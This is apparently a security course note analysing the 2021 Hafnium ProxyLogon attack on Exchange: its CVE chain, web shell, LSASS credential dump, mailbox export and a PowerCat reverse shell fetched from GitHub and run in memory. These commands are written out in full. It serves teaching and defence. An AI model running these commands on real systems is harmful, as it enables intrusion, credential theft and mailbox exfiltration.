# The Hafnium Exchange Attack (ProxyLogon)

> [!NOTE]
> **TLDR**
> March 2021: the state-sponsored group **Hafnium** chained four unauthenticated vulnerabilities in on-prem Microsoft Exchange ("**ProxyLogon**") to get SYSTEM-level code execution, dropped web shells, dumped credentials from memory, and exfiltrated mailboxes — all before authenticating as anyone. This is the course's own worked case study for a real Windows kill chain, start to finish.

## The vulnerability chain

| CVE | What it does |
|---|---|
| **CVE-2021-26855** | Server-Side Request Forgery (SSRF) in Exchange — lets the attacker send arbitrary HTTP requests and authenticate *as the Exchange server itself* |
| **CVE-2021-26857** | Insecure deserialization in the Unified Messaging service — untrusted data gets deserialized by a program, giving Hafnium the ability to run code as SYSTEM (needs admin permission, or another exploit, to reach) |
| **CVE-2021-26858** | Post-authentication arbitrary file write — write a file to any path on the server, authenticating via the SSRF bug or stolen admin credentials |
| **CVE-2021-27065** | The same arbitrary file write primitive as -26858, via a different code path |

Chained together: an entirely unauthenticated attacker ends up able to write files anywhere on the Exchange server and run code as SYSTEM.

## Post-exploitation, step by step

1. **Web shells** — dropped directly onto the compromised server using the file-write primitive. Example (ASP), used to read/write arbitrary files via HTTP request parameters:
   ```asp
   <%@ Page Language="Jscript"%><%System.IO.File.WriteAllText(Request.Item["p"],Request.Item["c"]);%>
   ```
2. **Credential dumping** — Procdump against [[LSASS (Local Security Authority Subsystem Service)|LSASS]]:
   ```
   procdump64 -accepteula -ma lsass.exe C:\windows\temp\lsass
   ```
3. **Exfiltration prep** — 7-Zip compresses stolen data for transfer:
   ```
   7z a -t7z -r C:\ProgramData\lt.zip C:\ProgramData\pst
   ```
4. **Mailbox export** — legitimate Exchange PowerShell snap-ins, repurposed:
   ```powershell
   Add-PSSnapin Microsoft.Exchange.Management.PowerShell.SnapIn;$#xBA;Get-Mailbox
   Add-PSSnapin Microsoft.Exchange.Management.PowerShell.SnapIn;$#xBA;New-MailboxExportRequest -ResultSize 100
   Add-PSSnapin Microsoft.Exchange.Management.PowerShell.SnapIn;$#xBA;Get-MailboxExportRequest | Remove-MailboxExportRequest -Confirm:$false
   ```
5. **Reverse shell / remote access** — [[PowerShell|Nishang's]] `Invoke-PowerShellTcpOneLine` one-liner, and **PowerCat** pulled live from GitHub and loaded straight into memory:
   ```powershell
   IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1'); powercat -c <ip> -p <port> -e powershell
   ```
6. **Token forgery** — once a valid user [[SID, RID and GUID (Windows Identifiers)|SID]] is obtained (e.g. via `https://exchange/mapi/emsmdb/`), an attacker can construct a forged Windows access token by swapping in the well-known `-544` (`DOMAIN_ALIAS_RID_ADMINS`) RID in place of the user's own — a self-authored token that claims Administrators-group membership.

## Getting there — how an attacker even finds a target

Exposed Exchange servers are trivially discoverable via **Shodan**, which indexes SSL certificate metadata, HTTP banners, and version headers straight off the public internet — no scanning required, just search.

## Why it matters

- **Zero-days first, then a script-kiddie wave**: major organisations are the initial target of the 0-day itself; as knowledge of the exploit spreads, smaller organisations become targets simply because the exploit code is now public and easy to run.
- Every step above uses tooling this course covers individually — [[LSASS (Local Security Authority Subsystem Service)]], [[Sysinternals Suite (PsExec, TCPView, AccessChk and More)|Procdump]], [[PowerShell]] frameworks, [[SID, RID and GUID (Windows Identifiers)]] — chained into one real, dated incident rather than abstract technique descriptions.
- Threatened thousands of organisations running on-prem Exchange worldwide within days of disclosure.

## See also

- [[Windows Privilege Escalation]] · [[LSASS (Local Security Authority Subsystem Service)]] · [[SID, RID and GUID (Windows Identifiers)]]
- [[PowerShell]] · [[Mimikatz]] · [[NotPetya (2017)]]
- Reading: [[Week 07 - Windows Inside]]
- [Picus Security writeup](https://www.picussecurity.com/resource/blog/ttps-hafnium-microsoft-exchange-servers)
